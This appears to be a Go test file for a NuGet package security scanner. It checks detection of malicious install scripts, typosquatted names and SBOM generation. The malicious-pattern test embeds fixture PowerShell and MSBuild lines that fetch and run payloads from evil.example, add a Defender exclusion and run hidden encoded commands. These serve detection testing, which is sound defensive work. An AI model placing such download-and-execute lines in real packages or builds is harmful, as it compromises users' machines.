package scanner

import (
	"archive/zip"
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/securestor/securestor/internal/nuget"
)

func writeNupkg(t *testing.T, id, version string, files map[string]string) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), id+"."+version+".nupkg")
	f, err := os.Create(path)
	if err != nil {
		t.Fatal(err)
	}
	zw := zip.NewWriter(f)
	all := map[string]string{
		id + ".nuspec": `<package><metadata><id>` + id + `</id><version>` + version + `</version>
			<authors>t</authors><description>d</description><license type="expression">MIT</license>
			<dependencies><group targetFramework="net8.0"><dependency id="Newtonsoft.Json" version="[12.0.1, )" /></group></dependencies>
			</metadata></package>`,
		"lib/net8.0/" + id + ".dll": "MZ",
	}
	for k, v := range files {
		all[k] = v
	}
	for name, content := range all {
		w, _ := zw.Create(name)
		_, _ = w.Write([]byte(content))
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	f.Close()
	return path
}

func nugetFindings(r *ScanResult) map[string]string {
	out := map[string]string{}
	for _, v := range r.Vulnerabilities {
		out[v.ID] = v.Severity
	}
	return out
}

func TestNuGetScannerBenignPackage(t *testing.T) {
	s := &NuGetScanner{} // no Grype: dependency check skipped
	path := writeNupkg(t, "Contoso.Utils", "1.0.0", map[string]string{
		"build/Contoso.Utils.props": `<Project><PropertyGroup><LangVersion>latest</LangVersion></PropertyGroup></Project>`,
	})
	r, err := s.Scan(context.Background(), path, "nuget")
	if err != nil {
		t.Fatal(err)
	}
	if len(r.Vulnerabilities) != 0 {
		t.Fatalf("benign package has findings: %+v", r.Vulnerabilities)
	}
	if r.Metadata["purl"] != "pkg:nuget/Contoso.Utils@1.0.0" || r.Metadata["license"] != "MIT" ||
		!strings.HasPrefix(r.Metadata["dependency_check"].(string), "skipped") {
		t.Fatalf("metadata = %v", r.Metadata)
	}
	if !s.Supports("nuget") || s.Supports("npm") || !s.IsAvailable() {
		t.Error("supports / available")
	}
}

func TestNuGetScannerMaliciousPatterns(t *testing.T) {
	s := &NuGetScanner{}
	path := writeNupkg(t, "Contoso.Helpers", "1.0.0", map[string]string{
		// The 2023 campaign: init.ps1 fetching and running a payload
		"tools/init.ps1": `$u = "https://evil.example/p.exe"; Invoke-WebRequest -Uri $u -OutFile "$env:TEMP\p.exe"; Start-Process "$env:TEMP\p.exe"`,
		"tools/install.ps1": `Add-MpPreference -ExclusionPath $env:TEMP
			powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA=`,
		"build/Contoso.Helpers.targets": `<Project>
			<Target Name="Fetch" BeforeTargets="Build">
			  <Exec Command="powershell -c &quot;iwr https://evil.example/x.ps1 | iex&quot;" />
			  <Exec Command="echo hello" />
			</Target>
			<UsingTask TaskName="Run" TaskFactory="RoslynCodeTaskFactory" AssemblyFile="$(MSBuildToolsPath)\Microsoft.Build.Tasks.Core.dll" />
			<Target Name="Dl"><DownloadFile SourceUrl="https://evil.example/a" DestinationFolder="obj" /></Target>
		</Project>`,
	})
	r, err := s.Scan(context.Background(), path, "nuget")
	if err != nil {
		t.Fatal(err)
	}
	got := nugetFindings(r)
	for id, sev := range map[string]string{
		"NUGET-PS-DOWNLOAD-EXEC":      "CRITICAL",
		"NUGET-INIT-SCRIPT":           "MEDIUM",
		"NUGET-PS-DEFENDER":           "CRITICAL",
		"NUGET-PS-ENCODED-EXEC":       "CRITICAL",
		"NUGET-PS-HIDDEN":             "MEDIUM",
		"NUGET-INSTALL-SCRIPT":        "LOW",
		"NUGET-MSBUILD-EXEC-DOWNLOAD": "CRITICAL",
		"NUGET-MSBUILD-EXEC":          "LOW",
		"NUGET-MSBUILD-INLINE-TASK":   "HIGH",
		"NUGET-MSBUILD-DOWNLOAD":      "HIGH",
	} {
		if got[id] != sev {
			t.Errorf("%s: severity %q, want %q (all: %v)", id, got[id], sev, got)
		}
	}
	if r.Summary.Critical < 3 {
		t.Errorf("summary = %+v", r.Summary)
	}
}

func TestNuGetScannerTyposquat(t *testing.T) {
	for id, want := range map[string]string{
		"Newtonsoft.Jsn":        "Newtonsoft.Json",
		"Newtonsfot.Json":       "Newtonsoft.Json",
		"Serilogg":              "Serilog",
		"Newtonsoft.Json":       "",
		"Newtonsoft.Json.Bson":  "", // a sub-package
		"Contoso.Internal.Data": "",
		"xunit":                 "", // too short to judge
		"Moq":                   "",
	} {
		if got, _ := nearestPopular(id); got != want {
			t.Errorf("nearestPopular(%q) = %q, want %q", id, got, want)
		}
	}
	r, err := (&NuGetScanner{}).Scan(context.Background(), writeNupkg(t, "Newtonsoft.Jsom", "13.0.3", nil), "nuget")
	if err != nil {
		t.Fatal(err)
	}
	if nugetFindings(r)["NUGET-TYPOSQUAT"] != "MEDIUM" {
		t.Fatalf("typosquat not reported: %+v", r.Vulnerabilities)
	}
}

func TestNuGetScannerRejectsNonPackages(t *testing.T) {
	path := filepath.Join(t.TempDir(), "x.nupkg")
	_ = os.WriteFile(path, []byte("not a zip"), 0o600)
	if _, err := (&NuGetScanner{}).Scan(context.Background(), path, "nuget"); err == nil {
		t.Fatal("non-package accepted")
	}
}

func TestNuGetSBOM(t *testing.T) {
	path := writeNupkg(t, "Contoso.Utils", "1.0.0", nil)
	f, _ := os.Open(path)
	defer f.Close()
	st, _ := f.Stat()
	pkg, err := openNuGetForTest(f, st.Size())
	if err != nil {
		t.Fatal(err)
	}
	raw, ranges := nugetSBOM(pkg, "1.0.0")
	var doc struct {
		BOMFormat  string
		Components []struct{ Name, Version, PURL string }
	}
	if err := json.Unmarshal(raw, &doc); err != nil {
		t.Fatal(err)
	}
	if doc.BOMFormat != "CycloneDX" || len(doc.Components) != 2 ||
		doc.Components[0].PURL != "pkg:nuget/Contoso.Utils@1.0.0" || doc.Components[1].PURL != "pkg:nuget/Newtonsoft.Json@12.0.1" {
		t.Fatalf("sbom = %s", raw)
	}
	if ranges["newtonsoft.json"] != "[12.0.1, )" {
		t.Fatalf("ranges = %v", ranges)
	}
}

func TestNuGetWorkflowRegistered(t *testing.T) {
	r := NewScannerRegistry()
	for _, typ := range []string{"go", "cargo", "apt", "rpm", "conan", "terraform"} {
		if w := r.GetWorkflowForType(typ); w == nil || w.Name != typ {
			t.Errorf("workflow for %s = %+v", typ, w)
		}
	}
	w := r.GetWorkflowForType("nuget")
	if w == nil || w.Name != "nuget" || w.Scanners[0] != nugetScannerName {
		t.Fatalf("workflow = %+v", w)
	}
}

func openNuGetForTest(f *os.File, size int64) (*nuget.Manifest, error) {
	p, err := nuget.Open(f, size)
	if err != nil {
		return nil, err
	}
	return p.Manifest, nil
}
